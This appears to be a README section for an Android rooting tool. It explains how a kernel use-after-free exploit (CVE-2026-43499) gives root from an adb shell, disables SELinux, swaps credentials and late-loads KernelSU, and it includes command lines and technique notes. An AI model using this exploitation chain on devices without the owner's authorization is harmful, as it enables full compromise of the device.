# How the method works

Chain (all in RAM; nothing is written to partitions):

```
adb shell (uid=2000, shell)
  └─ ./lsprivilege --load-prebuilt-profile profile.bin      (LSPrivilege 1.2 (632))
        profile: PRIV1 prebuilt for exact kernel 5.15.180-android13-8-00018-g9b2308ac0ad6-ab14563692
        route:   multicast_waiter (CVE-2026-43499, GhostLock PI-futex UAF -> kernel write)
        W1  SELinux permissive (or scratch repair)
        W2  cred = init_cred (+8 repair) -> child is root!
        W3  seccomp bypass  -- skipped in adb/shell flow (Seccomp=0, no app filter)
        handoff -> runs the root script and starts ksud late-load
                    via /data/local/tmp/ksud (wrapper appends --allow-shell)
  └─ ksud --kmi android13-5.15 late-load -> loads kernelsu.ko (aarch64_android13-5.15_kernelsu.ko)
        ksu.log: policy fixup rc=0 ; late-load exit=0 ; KernelSU module loaded
  └─ KernelSU-Next manager (v3.4.2) sees the live module
        su -c id -> uid=0(root) ... context=u:r:ksu:s0 ; getenforce -> Enforcing
```

Notes:

- **PRIV1 profile**: generated for the exact `uname -r`; offsets are not transferable to other
  kernels/builds. LSPrivilege ships it in `LSPrivilege-kernel-profiles.zip` (file name is the
  kernel string).
- **`multicast_waiter` route**: uses a multicast socket group filter copied on the kernel stack as
  the page carrier for the GhostLock rt_mutex waiter UAF write; CPU pair main=0 / consumer=1 is
  chosen automatically.
- **Why the `ksud` wrapper**: `LSPRIVILEGE_KSUD` points to `/data/local/tmp/ksud`, which appends
  `--allow-shell` to every invocation so the late-loaded KernelSU grants `su` to the adb shell.
  The wrapper is only invoked in the handoff, after the exploit has succeeded.
- **Why W3 is skipped**: in the adb/shell flow the process has no app seccomp filter
  (`Seccomp=0 Seccomp_filters=0`), so the seccomp-bypass stage is not needed. The app flow may
  differ.
- **Temporary**: the module is late-loaded into the running kernel; a full reboot clears it and
  loads the stock kernel again. `su` and the manager work only until reboot.
- **Reverting**: just reboot. Nothing persistent was changed (no partition writes).
